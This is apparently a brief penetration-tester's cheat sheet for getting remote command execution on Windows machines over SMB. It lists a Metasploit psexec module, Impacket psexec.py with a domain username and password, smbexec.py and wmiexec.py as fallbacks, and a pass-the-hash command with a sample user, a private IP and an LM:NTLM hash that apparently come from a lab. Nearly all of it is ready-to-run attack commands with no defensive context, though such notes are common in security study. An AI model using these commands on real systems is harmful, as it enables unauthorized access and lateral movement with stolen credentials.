# Metasploit:
`use windows/smb/psexec`

# PSexec.py:
`./psexec.py <domain>/<username>:<password>@<IP/host>`

## If no success with PsExec, use:
`smbexec.py`
`wmiexec.py`


## With hash:
`psexec.py <username>:@<IP> -hashes <LM:NTLM>`

`psexec.py fcastle:@10.0.2.9 -hashes aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b`